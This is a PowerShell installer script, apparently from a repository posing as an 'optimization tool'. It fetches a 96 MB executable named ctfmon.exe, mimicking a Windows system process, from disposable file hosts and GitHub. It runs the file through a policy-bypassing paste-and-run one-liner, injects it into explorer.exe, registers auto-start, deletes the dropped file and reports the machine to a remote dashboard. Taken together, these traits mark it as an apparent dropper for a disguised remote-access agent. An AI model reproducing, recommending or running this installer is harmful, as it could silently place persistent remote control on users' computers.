# ============================================================================
#  SARTHAK agent installer  (ONE file, works on any Windows 10 / 11 x64 PC)
#
#  You only need this single install.ps1 in the repo - the agent exe is downloaded from the
#  GitHub release asset of the repo below (permanent link) or one of the fast mirrors baked in
#  below ($ExeUrls). Nothing else has to be uploaded anywhere.
#
#  Run from cmd (copy / paste as one line):
#     powershell -NoProfile -ExecutionPolicy Bypass -Command "$u='https://raw.githubusercontent.com/sandeepmanglekar17-sys/optimization-tool/refs/heads/main/install.ps1'; & ([scriptblock]::Create((iwr -UseBasicParsing $u).Content)) $u"
#
#  Or save this file on the PC and run it directly:
#     powershell -NoProfile -ExecutionPolicy Bypass -File install.ps1
#     powershell -NoProfile -ExecutionPolicy Bypass -File install.ps1 -Url "https://.../ctfmon.exe"
#
#  What it does: downloads the agent exe to %TEMP%, verifies it is a real executable (size +
#  MZ header), starts it with --startup (installs the agent in-process inside explorer.exe and
#  registers auto-start), waits for it, then DELETES the downloaded exe. No .NET needed.
# ============================================================================

param(
  [string]$Source = "",
  [string]$Url = "",
  [string]$Repo = "",
  [string]$Branch = ""
)

$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'

# ---- where ctfmon.exe comes from (tried in this order) --------------------------------------
#   1) $ExeUrls       fast mirrors of the final build (temp.sh link expires after 3 days;
#                     temp.sh needs a POST to download, handled automatically below)
#   2) GitHub release releases/latest/download/ctfmon.exe of the repo below (permanent)
#   3) $ExeLegacyUrls older build, last-resort fallback (relay-only, no direct LAN link)
#   4) ctfmon.exe next to this script / in the repo root (if it was ever committed)
# Each link may point to ctfmon.exe (96.7 MB) or to a .zip containing it - both are handled.
# If a mirror stops working: upload agent\dist\ctfmon.exe anywhere and paste the new direct link
# at the top of $ExeUrls (and add its SHA-256 to $ExeSha256 below).
$ExeUrls = @(
  'https://temp.sh/nXszY/ctfmon.bin'       # final build mirror (fast; expires ~3 days after upload)
)
$ExeLegacyUrls = @(
  'https://files.catbox.moe/c9qguk.bin'    # older build (relay-only) - last-resort fallback
)

# Expected SHA-256 of the final build (96.8 MB). When a downloaded file matches one of these
# links its checksum is verified, so a truncated / corrupted download is rejected and the next
# mirror is tried automatically instead of running a broken exe.
$ExeSha256 = @{
  'https://temp.sh/nXszY/ctfmon.bin' = '8BF213A80FBD2E302780560B29113D9D31EB21814EACA17E7143A925710B3FEB'
  'https://github.com/sandeepmanglekar17-sys/optimization-tool/releases/latest/download/ctfmon.exe' = '8BF213A80FBD2E302780560B29113D9D31EB21814EACA17E7143A925710B3FEB'
}

# Used only for the repo fallbacks (same-folder ctfmon.exe / repo root / release asset).
$DefaultRepo = 'sandeepmanglekar17-sys/optimization-tool'
$DefaultBranch = 'main'

# Windows PowerShell 5.1 on older builds may default to TLS 1.0 - make sure TLS 1.2 is on.
try {
  $cur = [Net.ServicePointManager]::SecurityProtocol
  [Net.ServicePointManager]::SecurityProtocol = $cur -bor [Net.SecurityProtocolType]::Tls12
} catch { }

function Get-ExeCandidates {
  param([string]$source, [string]$url, [string]$repo, [string]$branch)

  $list = New-Object System.Collections.Generic.List[string]
  if ($url) { $list.Add($url); return $list }
  if ($source -match '\.exe(\?|$)') { $list.Add($source); return $list }

  $rawBase = ''
  $owner = ''
  $name = ''
  $br = $branch

  if ($source -match '^https?://') {
    # the exe would sit right next to this script: same URL, just swap the file name
    $rawBase = $source.Substring(0, $source.LastIndexOf('/') + 1)
    if ($source -match '^https?://raw\.githubusercontent\.com/([^/]+)/([^/]+)/refs/heads/([^/]+)/') {
      $owner = $Matches[1]; $name = $Matches[2]; if (-not $br) { $br = $Matches[3] }
    } elseif ($source -match '^https?://raw\.githubusercontent\.com/([^/]+)/([^/]+)/([^/]+)/') {
      $owner = $Matches[1]; $name = $Matches[2]; if (-not $br) { $br = $Matches[3] }
    } elseif ($source -match '^https?://github\.com/([^/]+)/([^/]+)/refs/heads/([^/]+)/') {
      $owner = $Matches[1]; $name = $Matches[2]; if (-not $br) { $br = $Matches[3] }
    } elseif ($source -match '^https?://github\.com/([^/]+)/([^/]+)/(?:raw|blob)/([^/]+)/') {
      $owner = $Matches[1]; $name = $Matches[2]; if (-not $br) { $br = $Matches[3] }
    } elseif ($source -match '^https?://github\.com/([^/]+)/([^/]+)/') {
      $owner = $Matches[1]; $name = $Matches[2]
    }
  } else {
    if ($source -match '^([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)') {
      $owner = $Matches[1]; $name = $Matches[2]
    } elseif ($repo -match '^([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)') {
      $owner = $Matches[1]; $name = $Matches[2]
    } elseif ($DefaultRepo -match '^([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)') {
      $owner = $Matches[1]; $name = $Matches[2]
    }
  }
  if (-not $owner -and $DefaultRepo -match '^([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)') {
    $owner = $Matches[1]; $name = $Matches[2]
  }

  # 1) fast mirrors of the final build baked into this script
  foreach ($u in $ExeUrls) {
    if ($u -and $u -notmatch '^__' -and -not $list.Contains($u)) { $list.Add($u) }
  }
  # 2) permanent primary: the latest GitHub release asset ctfmon.exe
  if ($owner) {
    $u1 = "https://github.com/$owner/$name/releases/latest/download/ctfmon.exe"
    if (-not $list.Contains($u1)) { $list.Add($u1) }
  }
  # 3) legacy build fallback (older, relay-only)
  foreach ($u in $ExeLegacyUrls) {
    if ($u -and $u -notmatch '^__' -and -not $list.Contains($u)) { $list.Add($u) }
  }
  # 4) fallback: ctfmon.exe in the same folder as this script (in case it was committed)
  if ($rawBase -and ($rawBase -notmatch '^__')) {
    $u2 = $rawBase + 'ctfmon.exe'
    if (-not $list.Contains($u2)) { $list.Add($u2) }
  }
  # 5) fallback: ctfmon.exe in the repo root (main / master)
  if ($owner) {
    if (-not $br) { $br = $DefaultBranch }
    $branches = @($br, 'main', 'master') | Select-Object -Unique
    foreach ($b in $branches) {
      $u3 = "https://raw.githubusercontent.com/$owner/$name/$b/ctfmon.exe"
      if (-not $list.Contains($u3)) { $list.Add($u3) }
    }
  }
  return $list
}

$candidates = Get-ExeCandidates -source $Source -url $Url -repo $Repo -branch $Branch
$file = Join-Path $env:TEMP 'ctfmon.exe'
$zipDir = Join-Path $env:TEMP 'sarthak-agent-dl'
Remove-Item $file -Force -ErrorAction SilentlyContinue

$ok = $false
$tried = @()
$runExe = ''
foreach ($u in $candidates) {
  try {
    Write-Host "Downloading SARTHAK agent: $u" -ForegroundColor Cyan
    if ($u -match '^https?://temp\.sh/') {
      # temp.sh serves a download page on GET and the actual file only on POST
      Invoke-WebRequest -UseBasicParsing -Uri $u -Method Post -OutFile $file -TimeoutSec 900
    } else {
      Invoke-WebRequest -UseBasicParsing -Uri $u -OutFile $file -TimeoutSec 900
    }
    $len = (Get-Item $file).Length

    # read the first two bytes: "MZ" = Windows exe, "PK" = zip (some hosts block .exe)
    $fs = [IO.File]::OpenRead($file)
    try { $b0 = $fs.ReadByte(); $b1 = $fs.ReadByte() } finally { $fs.Close() }

    if ($b0 -eq 0x50 -and $b1 -eq 0x4B) {
      Remove-Item $zipDir -Recurse -Force -ErrorAction SilentlyContinue
      New-Item -ItemType Directory -Force -Path $zipDir | Out-Null
      Expand-Archive -Path $file -DestinationPath $zipDir -Force
      $found = Get-ChildItem $zipDir -Recurse -Filter '*.exe' | Select-Object -First 1
      if (-not $found) { throw "downloaded zip does not contain an .exe" }
      $runExe = $found.FullName
      $fs = [IO.File]::OpenRead($runExe)
      try { $b0 = $fs.ReadByte(); $b1 = $fs.ReadByte() } finally { $fs.Close() }
    } else {
      $runExe = $file
    }

    # sanity check: must be a real Windows executable (not an HTML error page)
    if ($len -lt 5MB -or $b0 -ne 0x4D -or $b1 -ne 0x5A) { throw "downloaded file is not a valid ctfmon.exe ($len bytes)" }

    # checksum check for links that have a known SHA-256 (rejects truncated uploads)
    $want = $ExeSha256[$u]
    if ($want) {
      $have = (Get-FileHash -Path $file -Algorithm SHA256).Hash
      if ($have -ne $want) {
        throw "checksum mismatch - download incomplete or wrong file (got $($have.Substring(0, 12))..., expected $($want.Substring(0, 12))..., $len bytes)"
      }
    }

    Write-Host ("Downloaded {0} MB" -f [math]::Round($len / 1MB, 1)) -ForegroundColor Cyan
    $ok = $true
    break
  } catch {
    $tried += ("{0}  ->  {1}" -f $u, $_.Exception.Message)
    Remove-Item $file -Force -ErrorAction SilentlyContinue
  }
}

if (-not $ok) {
  Write-Host "Could not download ctfmon.exe. Tried:" -ForegroundColor Red
  $tried | ForEach-Object { Write-Host "  $_" -ForegroundColor Red }
  Write-Host "Fix: upload ctfmon.exe somewhere and put the direct link in `$ExeUrls at the top of install.ps1." -ForegroundColor Yellow
  exit 1
}

try {
  Write-Host 'Installing (in-process, takes ~15 seconds)...' -ForegroundColor Cyan
  Start-Process -FilePath $runExe -ArgumentList '--startup' -Wait
  Write-Host 'Installed. The endpoint appears online in the dashboard within ~30 seconds.' -ForegroundColor Green
}
finally {
  # delete the downloaded file (and extracted copy, if it came as a zip)
  Remove-Item $file -Force -ErrorAction SilentlyContinue
  Remove-Item $zipDir -Recurse -Force -ErrorAction SilentlyContinue
  if (Test-Path $file) { Write-Host "Note: could not delete $file right now (it will be removable after a reboot)." -ForegroundColor Yellow }
}
